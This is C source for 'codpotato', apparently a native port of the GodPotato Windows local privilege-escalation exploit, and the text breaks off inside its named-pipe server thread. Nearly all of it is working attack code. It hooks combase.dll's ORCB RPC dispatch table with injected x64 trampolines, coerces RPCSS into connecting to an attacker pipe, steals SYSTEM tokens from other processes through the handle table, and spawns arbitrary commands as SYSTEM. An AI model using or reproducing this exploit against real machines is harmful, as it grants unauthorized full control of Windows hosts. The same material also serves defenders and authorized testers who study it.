/*
 * codpotato.c — native (C) port of GodPotato's SeImpersonate -> SYSTEM
 * technique.
 *
 * Original GodPotato (C#/.NET) by BeichenDream:
 *   https://github.com/BeichenDream/GodPotato
 *
 * Technique (same as the C# GodPotato):
 *   1. Find the ORCB RPC_SERVER_INTERFACE (IID 18f70770-8e64-11cf-9af1-0020af6e72f4)
 *      inside combase.dll of this process and hook its dispatch-table entry 0
 *      (the "UseProtseq" callback) with a thunk that injects an extra string
 *      binding pointing at a named pipe we own.
 *   2. Get the OBJREF of a local object (CoMarshalInterface), rewrite its
 *      dual-string-array to advertise "127.0.0.1" over ncacn_ip_tcp, then
 *      CoUnmarshalInterface -> RPCSS resolves the reference and calls back to
 *      the object exporter (us) through the hooked ORCB interface.
 *   3. Our hook answers with our named-pipe binding; RPCSS connects to the pipe
 *      as SYSTEM -> ImpersonateNamedPipeClient -> duplicate token -> spawn.
 *
 * Command to run, in precedence order:
 *   - argv[1..] joined with spaces (e.g.  codpotato.exe "cmd.exe /c whoami > out.txt")
 *   - env var CODP_CMD
 *   - default: cmd.exe /c whoami > C:\Windows\Temp\codp_whoami.txt
 *
 * Build (Linux, mingw-w64):  see README.md
 */
#define WIN32_LEAN_AND_MEAN
#include <windows.h>
#include <objbase.h>
#include <objidl.h>
#include <combaseapi.h>
#include <sddl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <stdarg.h>

/* ------------------------------------------------------------------ */
/* constants                                                          */
/* ------------------------------------------------------------------ */
#define ORCB_IID_BYTES { 0x70,0x07,0xf7,0x18, 0x64,0x8e, 0xcf,0x11, \
                         0x9a,0xf1, 0x00,0x20,0xaf,0x6e,0x72,0xf4 }

#define OBJREF_SIGNATURE 0x574f454dUL   /* "MEOW" */
#define OFF_RPC_IFACE_DISPATCH_TABLE 48
#define OFF_RPC_IFACE_INTERPRETER    80

static const WCHAR kPipeServerName[] = L"\\\\.\\pipe\\CodPotato\\pipe\\epmapper";
static const char  kPipeClientBind[] = "ncacn_np:localhost/pipe/CodPotato[\\pipe\\epmapper]";
static const char  kDummyBind[]      = "ncacn_ip_tcp:placeholder";

static HANDLE g_done_event = NULL;
static USHORT g_token_objtype = 0;
static WCHAR g_cmd_override[16384];
static int   g_has_cmd_override = 0;
static volatile LONG g_spawned = 0;

static void gplog(const char* fmt, ...);

static LONG CALLBACK g_veh(PEXCEPTION_POINTERS p)
{
    gplog("[veh] exception code=0x%lx addr=%p\n",
          (unsigned long)p->ExceptionRecord->ExceptionCode,
          p->ExceptionRecord->ExceptionAddress);
    return EXCEPTION_CONTINUE_SEARCH;
}

/* ------------------------------------------------------------------ */
/* small helpers                                                      */
/* ------------------------------------------------------------------ */
static void gplog(const char* fmt, ...)
{
    va_list ap;
    va_start(ap, fmt);
    vprintf(fmt, ap);
    va_end(ap);
    fflush(stdout);
}

static int is_readable(const void* p, size_t n)
{
    if (!p) return 0;
    MEMORY_BASIC_INFORMATION mbi;
    const BYTE* cur = (const BYTE*)p;
    const BYTE* end = cur + n;
    while (cur < end) {
        if (!VirtualQuery(cur, &mbi, sizeof(mbi))) return 0;
        if (mbi.State != MEM_COMMIT) return 0;
        if (mbi.Protect & (PAGE_NOACCESS | PAGE_GUARD)) return 0;
        const BYTE* next = (const BYTE*)mbi.BaseAddress + mbi.RegionSize;
        if (next <= cur) return 0;
        cur = next;
    }
    return 1;
}

static void hexdump(const char* tag, const BYTE* p, size_t n)
{
    size_t i;
    gplog("%s (%lu bytes):\n", tag, (unsigned long)n);
    for (i = 0; i < n; i++) {
        if (i % 16 == 0) gplog("  %04x: ", (unsigned)i);
        gplog("%02x ", p[i]);
        if (i % 16 == 15) gplog("\n");
    }
    if (n % 16) gplog("\n");
}

/* ------------------------------------------------------------------ */
/* ORCB hook: dispatch-table entry 0                                  */
/* ------------------------------------------------------------------ */
static int HookUseProtseq(void** ppdsaNewBindings, void** ppdsaNewSecurity)
{
    const char* eps[2];
    int entrieSize = 3;
    int memroySize;
    int offset = 0;
    BYTE* buf;
    int i, j;

    (void)ppdsaNewSecurity;
    gplog("[+] ORCB UseProtseq hook called (ppdsa=%p)\n", (void*)ppdsaNewBindings);
    eps[0] = kPipeClientBind;
    eps[1] = kDummyBind;

    for (i = 0; i < 2; i++) entrieSize += (int)strlen(eps[i]) + 1;
    memroySize = entrieSize * 2 + 10;
    /* Must come from the process heap (like Marshal.AllocHGlobal in the C#
       original): combase frees the buffer with HeapFree(GetProcessHeap(),..). */
    buf = (BYTE*)HeapAlloc(GetProcessHeap(), HEAP_ZERO_MEMORY, (size_t)memroySize);
    if (!buf) return 1;

    *(uint16_t*)(buf + offset) = (uint16_t)entrieSize;      offset += 2;
    *(uint16_t*)(buf + offset) = (uint16_t)(entrieSize - 2); offset += 2;

    for (i = 0; i < 2; i++) {
        int L = (int)strlen(eps[i]);
        for (j = 0; j < L; j++) {
            *(uint16_t*)(buf + offset) = (uint16_t)(unsigned char)eps[i][j];
            offset += 2;
        }
        offset += 2; /* NUL char */
    }

    if (ppdsaNewBindings) *ppdsaNewBindings = buf;
    gplog("[+] hook supplied bindings: %s (buf=%p entrieSize=%d)\n", eps[0], (void*)buf, entrieSize);
    gplog("[+] hook returning 0 to combase\n");
    return 0;
}

/*
 * Build a trampoline that forwards the last two of N arguments to
 * HookUseProtseq(ppdsaNewBindings, ppdsaNewSecurity).
 * x64: args 1..4 in rcx,rdx,r8,r9 ; arg i (i>=5) at [rsp + 0x28 + 8*(i-5)]
 */
static void* make_trampoline(int nparams, void* handler)
{
    BYTE code[64];
    int n = 0;
    void* p;

    if (nparams <= 2) {
        /* last two args are rcx, rdx: fall through to handler unchanged */
    } else if (nparams == 3) {
        /* last two: rdx, r8  -> rcx=rdx, rdx=r8 */
        code[n++] = 0x48; code[n++] = 0x89; code[n++] = 0xD1; /* mov rcx, rdx */
        code[n++] = 0x4C; code[n++] = 0x89; code[n++] = 0xC2; /* mov rdx, r8  */
    } else if (nparams == 4) {
        code[n++] = 0x4C; code[n++] = 0x89; code[n++] = 0xC1; /* mov rcx, r8  */
        code[n++] = 0x4C; code[n++] = 0x89; code[n++] = 0xCA; /* mov rdx, r9  */
    } else if (nparams == 5) {
        code[n++] = 0x4C; code[n++] = 0x89; code[n++] = 0xC9; /* mov rcx, r9  */
        code[n++] = 0x48; code[n++] = 0x8B; code[n++] = 0x54;
        code[n++] = 0x24; code[n++] = 0x28;                   /* mov rdx, [rsp+0x28] */
    } else {
        int d1 = 0x28 + 8 * (nparams - 6);
        int d2 = 0x28 + 8 * (nparams - 5);
        if (d1 > 0x7F || d2 > 0x7F) return NULL;
        code[n++] = 0x48; code[n++] = 0x8B; code[n++] = 0x4C;
        code[n++] = 0x24; code[n++] = (BYTE)d1;               /* mov rcx, [rsp+d1] */
        code[n++] = 0x48; code[n++] = 0x8B; code[n++] = 0x54;
        code[n++] = 0x24; code[n++] = (BYTE)d2;               /* mov rdx, [rsp+d2] */
    }

    code[n++] = 0x48; code[n++] = 0xB8;                        /* mov rax, imm64 */
    memcpy(code + n, &handler, 8); n += 8;
    code[n++] = 0xFF; code[n++] = 0xE0;                        /* jmp rax */

    p = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    if (!p) return NULL;
    memcpy(p, code, (size_t)n);
    FlushInstructionCache(GetCurrentProcess(), p, (SIZE_T)n);
    return p;
}

typedef struct {
    void** dispatch_array;   /* MIDL_SERVER_INFO.DispatchTable (array of fn ptrs) */
    void*  orig_fn;          /* original dispatch_array[0] */
    void*  tramp;
    int    param_count;
} OrcbHook;

static int find_orcb_and_hook(OrcbHook* out)
{
    HMODULE mod;
    BYTE* base;
    IMAGE_DOS_HEADER* dos;
    IMAGE_NT_HEADERS* nt;
    DWORD size, i;
    static const BYTE pat[20] = { 0x60,0,0,0, 0x70,0x07,0xf7,0x18, 0x64,0x8e,0xcf,0x11,
                                  0x9a,0xf1,0x00,0x20,0xaf,0x6e,0x72,0xf4 };
    static const BYTE guid[16] = { 0x70,0x07,0xf7,0x18, 0x64,0x8e,0xcf,0x11,
                                   0x9a,0xf1,0x00,0x20,0xaf,0x6e,0x72,0xf4 };

    memset(out, 0, sizeof(*out));

    mod = LoadLibraryA("combase.dll");
    if (!mod) { gplog("[-] LoadLibrary(combase.dll) failed err=%lu\n", GetLastError()); return 0; }
    base = (BYTE*)mod;
    dos = (IMAGE_DOS_HEADER*)base;
    nt = (IMAGE_NT_HEADERS*)(base + dos->e_lfanew);
    size = nt->OptionalHeader.SizeOfImage;
    gplog("[*] combase.dll base=%p size=0x%lx\n", (void*)base, (unsigned long)size);

    /* pass 1: full 20-byte pattern (Length==96 then the interface GUID) */
    for (i = 0; i + 20 <= size; i++) {
        if (memcmp(base + i, pat, 20) == 0) {
            BYTE* iface = base + i;
            void* dispatch_tbl = NULL;
            void* interp = NULL;
            void* midl_dt = NULL;
            void* proc_str = NULL;
            void* fmt_off = NULL;
            uint16_t first_fmt;
            uint8_t pcnt;

            memcpy(&dispatch_tbl, iface + OFF_RPC_IFACE_DISPATCH_TABLE, 8);
            memcpy(&interp,       iface + OFF_RPC_IFACE_INTERPRETER,     8);
            gplog("[*] candidate iface at %p dispatch_tbl=%p interp=%p\n",
                 (void*)iface, dispatch_tbl, interp);
            if (!is_readable(dispatch_tbl, 16) || !is_readable(interp, 64)) continue;

            /* RPC_DISPATCH_TABLE { uint32 count; pad; void** table; } */
            uint32_t count = 0;
            memcpy(&count, dispatch_tbl, 4);
            if (count == 0 || count > 64) continue;

            /* MIDL_SERVER_INFO: pStubDesc(0), DispatchTable(8), ProcString(16),
               FmtStringOffset(24), ThunkTable(32), ... */
            memcpy(&midl_dt,  (BYTE*)interp + 8,  8);
            memcpy(&proc_str, (BYTE*)interp + 16, 8);
            memcpy(&fmt_off,  (BYTE*)interp + 24, 8);
            if (!is_readable(midl_dt, 8) || !is_readable(proc_str, 32) || !is_readable(fmt_off, 2)) continue;

            memcpy(&first_fmt, fmt_off, 2);
            if (!is_readable((BYTE*)proc_str + first_fmt, 32)) continue;
            pcnt = *(uint8_t*)((BYTE*)proc_str + first_fmt + 19);

            gplog("[*] ORCB: count=%lu midl_dt=%p proc_str=%p fmt_off=%p fmt0=%u param_count=%u\n",
                 (unsigned long)count, midl_dt, proc_str, fmt_off,
                 (unsigned)first_fmt, (unsigned)pcnt);
            if (pcnt < 2 || pcnt > 14) { gplog("[!] odd param count, skipping\n"); continue; }

            {
                void* orig = NULL;
                void* tramp;
                DWORD oldp = 0;
                memcpy(&orig, midl_dt, 8);
                gplog("[*] original UseProtseq fn = %p\n", orig);

                tramp = make_trampoline((int)pcnt, (void*)HookUseProtseq);
                if (!tramp) { gplog("[-] trampoline alloc failed\n"); return 0; }

                if (!VirtualProtect(midl_dt, 8, PAGE_READWRITE, &oldp)) {
                    gplog("[-] VirtualProtect failed err=%lu\n", GetLastError());
                    return 0;
                }
                memcpy(midl_dt, &tramp, 8);
                VirtualProtect(midl_dt, 8, oldp, &oldp);

                out->dispatch_array = (void**)midl_dt;
                out->orig_fn = orig;
                out->tramp = tramp;
                out->param_count = (int)pcnt;
                gplog("[+] ORCB dispatch[0] hooked -> %p (trampoline)\n", tramp);
                return 1;
            }
        }
    }

    /* pass 2: bare GUID, accept if the preceding dword looks like the length */
    for (i = 4; i + 16 <= size; i++) {
        if (memcmp(base + i, guid, 16) == 0) {
            uint32_t len = 0;
            memcpy(&len, base + i - 4, 4);
            gplog("[*] bare GUID at %p, preceding dword=0x%lx\n",
                 (void*)(base + i), (unsigned long)len);
            if (len == 96) {
                /* re-run pass-1 logic on this address */
                BYTE* iface = base + i - 4;
                void* dispatch_tbl = NULL;
                void* interp = NULL;
                memcpy(&dispatch_tbl, iface + OFF_RPC_IFACE_DISPATCH_TABLE, 8);
                memcpy(&interp,       iface + OFF_RPC_IFACE_INTERPRETER,     8);
                if (is_readable(dispatch_tbl, 16) && is_readable(interp, 64)) {
                    void* midl_dt = NULL; void* proc_str = NULL; void* fmt_off = NULL;
                    uint16_t first_fmt = 0; uint8_t pcnt = 0; uint32_t count = 0;
                    void* orig = NULL; void* tramp; DWORD oldp = 0;
                    memcpy(&count, dispatch_tbl, 4);
                    memcpy(&midl_dt,  (BYTE*)interp + 8,  8);
                    memcpy(&proc_str, (BYTE*)interp + 16, 8);
                    memcpy(&fmt_off,  (BYTE*)interp + 24, 8);
                    if (count == 0 || count > 64) continue;
                    if (!is_readable(midl_dt, 8) || !is_readable(proc_str, 32) || !is_readable(fmt_off, 2)) continue;
                    memcpy(&first_fmt, fmt_off, 2);
                    if (!is_readable((BYTE*)proc_str + first_fmt, 32)) continue;
                    pcnt = *(uint8_t*)((BYTE*)proc_str + first_fmt + 19);
                    if (pcnt < 2 || pcnt > 14) continue;
                    memcpy(&orig, midl_dt, 8);
                    tramp = make_trampoline((int)pcnt, (void*)HookUseProtseq);
                    if (!tramp) return 0;
                    VirtualProtect(midl_dt, 8, PAGE_READWRITE, &oldp);
                    memcpy(midl_dt, &tramp, 8);
                    VirtualProtect(midl_dt, 8, oldp, &oldp);
                    out->dispatch_array = (void**)midl_dt;
                    out->orig_fn = orig;
                    out->tramp = tramp;
                    out->param_count = (int)pcnt;
                    gplog("[+] ORCB hooked via pass2 (pcnt=%u)\n", (unsigned)pcnt);
                    return 1;
                }
            }
        }
    }

    gplog("[-] ORCB RPC_SERVER_INTERFACE not found in combase.dll\n");
    return 0;
}

static void unhook_orcb(OrcbHook* h)
{
    if (h->dispatch_array && h->orig_fn) {
        DWORD oldp = 0;
        if (VirtualProtect(h->dispatch_array, 8, PAGE_READWRITE, &oldp)) {
            memcpy(h->dispatch_array, &h->orig_fn, 8);
            VirtualProtect(h->dispatch_array, 8, oldp, &oldp);
            gplog("[*] ORCB hook restored\n");
        }
    }
}

/* ------------------------------------------------------------------ */
/* minimal IStream over a memory buffer                               */
/* ------------------------------------------------------------------ */
typedef struct MemStream {
    IStreamVtbl* vtbl;
    BYTE*  buf;
    DWORD  len;
    DWORD  cap;
    DWORD  pos;
    LONG   ref;
} MemStream;

static HRESULT STDMETHODCALLTYPE ms_QueryInterface(IStream* This, const GUID* riid, void** ppv)
{
    (void)This;
    if (!ppv) return E_POINTER;
    *ppv = NULL;
    return E_NOINTERFACE;
}
static ULONG STDMETHODCALLTYPE ms_AddRef(IStream* This)
{
    MemStream* s = (MemStream*)This;
    return (ULONG)InterlockedIncrement(&s->ref);
}
static ULONG STDMETHODCALLTYPE ms_Release(IStream* This)
{
    MemStream* s = (MemStream*)This;
    return (ULONG)InterlockedDecrement(&s->ref);
}
static HRESULT STDMETHODCALLTYPE ms_Read(IStream* This, void* pv, ULONG cb, ULONG* pcbRead)
{
    MemStream* s = (MemStream*)This;
    ULONG avail, take;
    if (!pv) return E_POINTER;
    avail = (s->pos <= s->len) ? (s->len - s->pos) : 0;
    take = cb < avail ? cb : avail;
    if (take) memcpy(pv, s->buf + s->pos, take);
    s->pos += take;
    if (pcbRead) *pcbRead = take;
    return S_OK;
}
static HRESULT STDMETHODCALLTYPE ms_Write(IStream* This, const void* pv, ULONG cb, ULONG* pcbWritten)
{
    MemStream* s = (MemStream*)This;
    if (!pv) return E_POINTER;
    if (s->pos + cb > s->cap) {
        DWORD ncap = (s->pos + cb) * 2 + 256;
        BYTE* nb = (BYTE*)realloc(s->buf, ncap);
        if (!nb) return E_OUTOFMEMORY;
        s->buf = nb; s->cap = ncap;
    }
    memcpy(s->buf + s->pos, pv, cb);
    s->pos += cb;
    if (s->pos > s->len) s->len = s->pos;
    if (pcbWritten) *pcbWritten = cb;
    return S_OK;
}
static HRESULT STDMETHODCALLTYPE ms_Seek(IStream* This, LARGE_INTEGER move, DWORD origin, ULARGE_INTEGER* newpos)
{
    MemStream* s = (MemStream*)This;
    LONG64 np;
    LONGLONG delta = move.QuadPart;
    switch (origin) {
    case STREAM_SEEK_SET: np = delta; break;
    case STREAM_SEEK_CUR: np = (LONGLONG)s->pos + delta; break;
    case STREAM_SEEK_END: np = (LONGLONG)s->len + delta; break;
    default: return STG_E_INVALIDFUNCTION;
    }
    if (np < 0) return STG_E_INVALIDFUNCTION;
    s->pos = (DWORD)np;
    if (newpos) newpos->QuadPart = (ULONGLONG)np;
    return S_OK;
}
static HRESULT STDMETHODCALLTYPE ms_SetSize(IStream* This, ULARGE_INTEGER nsz)
{
    MemStream* s = (MemStream*)This;
    if (nsz.QuadPart > s->cap) {
        BYTE* nb = (BYTE*)realloc(s->buf, (size_t)nsz.QuadPart);
        if (!nb) return E_OUTOFMEMORY;
        s->buf = nb; s->cap = (DWORD)nsz.QuadPart;
    }
    s->len = (DWORD)nsz.QuadPart;
    return S_OK;
}
static HRESULT STDMETHODCALLTYPE ms_CopyTo(IStream* This, IStream* dst, ULARGE_INTEGER cb,
                                          ULARGE_INTEGER* rb, ULARGE_INTEGER* wb)
{
    (void)This; (void)dst; (void)cb; (void)rb; (void)wb;
    return E_NOTIMPL;
}
static HRESULT STDMETHODCALLTYPE ms_Commit(IStream* This, DWORD flags)
{
    (void)This; (void)flags; return S_OK;
}
static HRESULT STDMETHODCALLTYPE ms_Revert(IStream* This) { (void)This; return S_OK; }
static HRESULT STDMETHODCALLTYPE ms_LockRegion(IStream* This, ULARGE_INTEGER o, ULARGE_INTEGER c, DWORD t)
{ (void)This; (void)o; (void)c; (void)t; return E_NOTIMPL; }
static HRESULT STDMETHODCALLTYPE ms_UnlockRegion(IStream* This, ULARGE_INTEGER o, ULARGE_INTEGER c, DWORD t)
{ (void)This; (void)o; (void)c; (void)t; return E_NOTIMPL; }
static HRESULT STDMETHODCALLTYPE ms_Stat(IStream* This, STATSTG* st, DWORD flag)
{
    MemStream* s = (MemStream*)This;
    (void)flag;
    if (!st) return E_POINTER;
    memset(st, 0, sizeof(*st));
    st->type = STGTY_STREAM;
    st->cbSize.QuadPart = (ULONGLONG)s->len;
    return S_OK;
}
static HRESULT STDMETHODCALLTYPE ms_Clone(IStream* This, IStream** ppstm)
{
    (void)This; if (ppstm) *ppstm = NULL; return E_NOTIMPL;
}

static IStreamVtbl g_memstream_vtbl = {
    ms_QueryInterface, ms_AddRef, ms_Release,
    ms_Read, ms_Write, ms_Seek, ms_SetSize, ms_CopyTo, ms_Commit,
    ms_Revert, ms_LockRegion, ms_UnlockRegion, ms_Stat, ms_Clone
};

static MemStream* memstream_new(void)
{
    MemStream* s = (MemStream*)calloc(1, sizeof(MemStream));
    if (!s) return NULL;
    s->vtbl = &g_memstream_vtbl;
    s->ref = 1;
    s->cap = 4096;
    s->buf = (BYTE*)malloc(s->cap);
    return s;
}

/* ------------------------------------------------------------------ */
/* fake IUnknown (object whose OBJREF we will marshal)                */
/* ------------------------------------------------------------------ */
typedef struct FakeVtbl {
    HRESULT (STDMETHODCALLTYPE *QueryInterface)(void* self, const GUID* riid, void** ppv);
    ULONG   (STDMETHODCALLTYPE *AddRef)(void* self);
    ULONG   (STDMETHODCALLTYPE *Release)(void* self);
} FakeVtbl;

typedef struct FakeObj {
    const FakeVtbl* vtbl;
    LONG ref;
} FakeObj;

static const GUID kIID_IUnknown = { 0x00000000, 0x0000, 0x0000,
                                    { 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46 } };

static HRESULT STDMETHODCALLTYPE fk_QI(void* self, const GUID* riid, void** ppv)
{
    if (!ppv) return E_POINTER;
    if (riid && memcmp(riid, &kIID_IUnknown, 16) == 0) { *ppv = self; return S_OK; }
    *ppv = NULL;
    return E_NOINTERFACE;
}
static ULONG STDMETHODCALLTYPE fk_AddRef(void* self)
{
    FakeObj* o = (FakeObj*)self;
    return (ULONG)InterlockedIncrement(&o->ref);
}
static ULONG STDMETHODCALLTYPE fk_Release(void* self)
{
    FakeObj* o = (FakeObj*)self;
    return (ULONG)InterlockedDecrement(&o->ref);
}
static const FakeVtbl g_fake_vtbl = { fk_QI, fk_AddRef, fk_Release };

/* ------------------------------------------------------------------ */
/* named pipe server thread + impersonation                           */
/* ------------------------------------------------------------------ */
static void print_token_user(HANDLE hTok)
{
    DWORD cb = 0;
    TOKEN_USER* tu;
    WCHAR name[256], dom[256], *sidstr = NULL;
    DWORD nl = 256, dl = 256;
    SID_NAME_USE use;

    GetTokenInformation(hTok, TokenUser, NULL, 0, &cb);
    if (!cb) return;
    tu = (TOKEN_USER*)malloc(cb);
    if (!tu) return;
    if (GetTokenInformation(hTok, TokenUser, tu, cb, &cb)) {
        if (ConvertSidToStringSidW(tu->User.Sid, &sidstr))
            gplog("[*] pipe-client token SID: %ls\n", sidstr);
        if (LookupAccountSidW(NULL, tu->User.Sid, name, &nl, dom, &dl, &use))
            gplog("[*] pipe-client token user: %ls\\%ls\n", dom, name);
        else
            gplog("[!] LookupAccountSid failed err=%lu\n", GetLastError());
        if (sidstr) LocalFree(sidstr);
    }
    free(tu);
}

static BOOL spawn_as_token(HANDLE hPrimary, const WCHAR* cmdline)
{
    STARTUPINFOW si;
    PROCESS_INFORMATION pi;
    WCHAR buf[1024];
    BOOL ok;
    DWORD e1 = 0, e2 = 0;

    memset(&si, 0, sizeof(si));
    si.cb = sizeof(si);
    memset(&pi, 0, sizeof(pi));

    wcsncpy(buf, cmdline, 1023); buf[1023] = 0;
    ok = CreateProcessAsUserW(hPrimary, NULL, buf, NULL, NULL, FALSE,
                              CREATE_NO_WINDOW, NULL, NULL, &si, &pi);
    if (!ok) {
        e1 = GetLastError();
        wcsncpy(buf, cmdline, 1023); buf[1023] = 0;
        ok = CreateProcessWithTokenW(hPrimary, 0, NULL, buf, CREATE_NO_WINDOW,
                                     NULL, NULL, &si, &pi);
        if (!ok) e2 = GetLastError();
    }
    if (ok) {
        gplog("[+] spawned process pid=%lu\n", (unsigned long)pi.dwProcessId);
        g_spawned = 1;
        if (pi.hProcess) CloseHandle(pi.hProcess);
        if (pi.hThread)  CloseHandle(pi.hThread);
        return TRUE;
    }
    gplog("[-] CreateProcessAsUser err=%lu ; CreateProcessWithToken err=%lu\n", e1, e2);
    return FALSE;
}


/* ------------------------------------------------------------------ */
/* SYSTEM-token hunt                          */
/* ------------------------------------------------------------------ */
typedef LONG (NTAPI *NtQSI_t)(ULONG, PVOID, ULONG, PULONG);

typedef struct {
    void*  ObjectPointer;
    void*  ProcessId;
    void*  HandleValue;
    ULONG  GrantedAccess;
    USHORT CreatorBackTrackIndex;
    USHORT ObjectType;
    ULONG  HandleAttributes;
    ULONG  Reserved;
} SHTE_EX;   /* 40 bytes on x64 */

#define SystemExtendedHandleInformation 64
#define ST_INFO_LEN_MISMATCH 0xC0000004UL

static BYTE* query_handles(ULONG* out_count, SIZE_T* out_size)
{
    static NtQSI_t pNt = NULL;
    ULONG size = 1 << 20;
    BYTE* buf = (BYTE*)malloc(size);
    ULONG ret = 0;
    LONG st;

    if (!pNt) {
        HMODULE n = GetModuleHandleA("ntdll.dll");
        pNt = (NtQSI_t)GetProcAddress(n, "NtQuerySystemInformation");
        if (!pNt) { gplog("[-] NtQuerySystemInformation missing\n"); free(buf); return NULL; }
    }
    for (;;) {
        st = pNt(SystemExtendedHandleInformation, buf, size, &ret);
        if ((ULONG)st == ST_INFO_LEN_MISMATCH) {
            BYTE* nb;
            size *= 2;
            nb = (BYTE*)realloc(buf, size);
            if (!nb) { free(buf); return NULL; }
            buf = nb;
            if (size > (1u << 30)) { free(buf); return NULL; }
            continue;
        }
        if (st != 0) { gplog("[-] NtQuerySystemInformation -> 0x%lx\n", (unsigned long)st); free(buf); return NULL; }
        break;
    }
    *out_size = size;
    *out_count = *(ULONG*)(buf);  /* NumberOfHandles (ULONG_PTR, low dword) */
    return buf;
}

static USHORT detect_token_objtype(void)
{
    HANDLE hTok = NULL;
    ULONG count = 0; SIZE_T size = 0;
    BYTE* buf;
    SHTE_EX* ent;
    DWORD mypid = GetCurrentProcessId();
    USHORT found = 0;
    ULONG i;

    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY | TOKEN_DUPLICATE, &hTok)) return 0;
    buf = query_handles(&count, &size);
    if (!buf) { CloseHandle(hTok); return 0; }
    ent = (SHTE_EX*)(buf + 16);  /* header = 2 x ULONG_PTR */
    for (i = 0; i < count; i++) {
        if ((DWORD)(ULONG_PTR)ent[i].ProcessId == mypid &&
            (HANDLE)ent[i].HandleValue == hTok) {
            found = ent[i].ObjectType;
            break;
        }
    }
    free(buf);
    CloseHandle(hTok);
    gplog("[*] token object type = %u\n", (unsigned)found);
    return found;
}

static int sid_is_system(HANDLE hTok)
{
    DWORD cb = 0, dummy = 0;
    BYTE* b;
    int ok = 0;
    GetTokenInformation(hTok, TokenUser, NULL, 0, &cb);
    if (!cb) return 0;
    b = (BYTE*)malloc(cb);
    if (!b) return 0;
    if (GetTokenInformation(hTok, TokenUser, b, cb, &dummy)) {
        TOKEN_USER* tu = (TOKEN_USER*)b;
        WCHAR* s = NULL;
        if (ConvertSidToStringSidW(tu->User.Sid, &s)) {
            ok = (wcscmp(s, L"S-1-5-18") == 0);
            LocalFree(s);
        }
    }
    free(b);
    return ok;
}

static DWORD token_integrity(HANDLE hTok)
{
    DWORD cb = 0, dummy = 0, level = 0;
    BYTE* b;
    GetTokenInformation(hTok, TokenIntegrityLevel, NULL, 0, &cb);
    if (!cb) return 0;
    b = (BYTE*)malloc(cb);
    if (!b) return 0;
    if (GetTokenInformation(hTok, TokenIntegrityLevel, b, cb, &dummy)) {
        TOKEN_MANDATORY_LABEL* tml = (TOKEN_MANDATORY_LABEL*)b;
        PUCHAR cnt = GetSidSubAuthorityCount(tml->Label.Sid);
        if (cnt && *cnt) level = *GetSidSubAuthority(tml->Label.Sid, (DWORD)(*cnt - 1));
    }
    free(b);
    return level;
}

static void try_enable_debug(HANDLE hTok)
{
    TOKEN_PRIVILEGES tp;
    LUID luid;
    if (LookupPrivilegeValueW(NULL, L"SeDebugPrivilege", &luid)) {
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = SE_PRIVILEGE_ENABLED;
        if (!AdjustTokenPrivileges(hTok, FALSE, &tp, sizeof(tp), NULL, NULL))
            gplog("[!] AdjustTokenPrivileges(SeDebug) err=%lu\n", GetLastError());
        else
            gplog("[*] SeDebugPrivilege adjust err=%lu\n", GetLastError());
    }
}

/* Walk the system handle table, duplicate a SYSTEM token out of another
   process, and return it (caller owns). Must be called while impersonating. */
static HANDLE find_system_token(USHORT tokenType)
{
    ULONG count = 0, i;
    SIZE_T size = 0;
    BYTE* buf;
    SHTE_EX* ent;
    HANDLE localProc = GetCurrentProcess();
    HANDLE proc = NULL;
    DWORD lastPid = 0xFFFFFFFF;
    DWORD opened = 0, tokenSeen = 0, duped = 0;
    HANDLE result = NULL;

    if (!tokenType) return NULL;
    buf = query_handles(&count, &size);
    if (!buf) return NULL;
    gplog("[*] system handle table: %lu handles\n", (unsigned long)count);
    ent = (SHTE_EX*)(buf + 16);

    for (i = 0; i < count; i++) {
        DWORD pid = (DWORD)(ULONG_PTR)ent[i].ProcessId;
        HANDLE hv = (HANDLE)ent[i].HandleValue;
        HANDLE dup = NULL;

        if (ent[i].ObjectType != tokenType) continue;
        if (ent[i].GrantedAccess == 0x0012019f) continue;
        if (pid == 0 || pid == GetCurrentProcessId()) continue;

        if (pid != lastPid) {
            if (proc) CloseHandle(proc);
            proc = OpenProcess(PROCESS_DUP_HANDLE | PROCESS_QUERY_INFORMATION, FALSE, pid);
            if (proc) opened++;
            lastPid = pid;
        }
        if (!proc) continue;
        tokenSeen++;

        if (!DuplicateHandle(proc, hv, localProc, &dup,
                             GENERIC_EXECUTE | GENERIC_READ | GENERIC_WRITE,
                             FALSE, 0))
            continue;
        duped++;

        if (sid_is_system(dup)) {
            DWORD il = token_integrity(dup);
            gplog("[+] SYSTEM token found: pid=%lu handle=%p integrity=0x%lx\n",
                  (unsigned long)pid, (void*)hv, (unsigned long)il);
            if (il >= SECURITY_MANDATORY_SYSTEM_RID) {
                result = dup;
                dup = NULL;
                break;
            }
        }
        if (dup) CloseHandle(dup);
    }

    if (proc) CloseHandle(proc);
    free(buf);
    gplog("[*] token hunt: processes opened=%lu token-handles=%lu duplicated=%lu\n",
          (unsigned long)opened, (unsigned long)tokenSeen, (unsigned long)duped);
    return result;
}

static DWORD WINAPI pipe_thread(LPVOID param)
{
    SECURITY_DESCRIPTOR sd;
    SECURITY_ATTRIBUTES sa;
    PSECURITY_DESCRIPTOR psd = NULL;
    HANDLE hPipe;
    WCHAR cmd[16384];
    DWORD n;

    (void)param;
    memset(&sa, 0, sizeof(sa));

    if (ConvertStringSecurityDescriptorToSecurityDescriptorW(L"D:(A;OICI;GA;;;WD)",
            SDDL_REVISION_1, &psd, NULL)) {
        sa.nLength = sizeof(sa);
        sa.lpSecurityDescriptor = psd;
        sa.bInheritHandle = FALSE;
    }

    hPipe = CreateNamedPipeW(kPipeServerName, PIPE_ACCESS_DUPLEX,
                             PIPE_TYPE_BYTE | PIPE_READMODE_BYTE | PIPE_WAIT,
                             PIPE_UNLIMITED_INSTANCES, 521, 0, 123,
                             psd ? &sa : NULL);
    gplog("[*] CreateNamedPipe %ls -> %p (err=%lu)\n", kPipeServerName, (void*)hPipe, GetLastError());
    if (hPipe == INVALID_HANDLE_VALUE) { if (psd) LocalFree(psd); return 1; }

    gplog("[*] pipe thread: calling ConnectNamedPipe (blocking)\n");
    if (!ConnectNamedPipe(hPipe, NULL) && GetLastError() != ERROR_PIPE_CONNECTED) {
        gplog("[-] ConnectNamedPipe failed err=%lu\n", GetLastError());
        CloseHandle(hPipe);
        if (psd) LocalFree(psd);
        if (g_done_event) SetEvent(g_done_event);
        return 1;
    }
    gplog("[+] pipe connected! (rpcss/client arrived)\n");

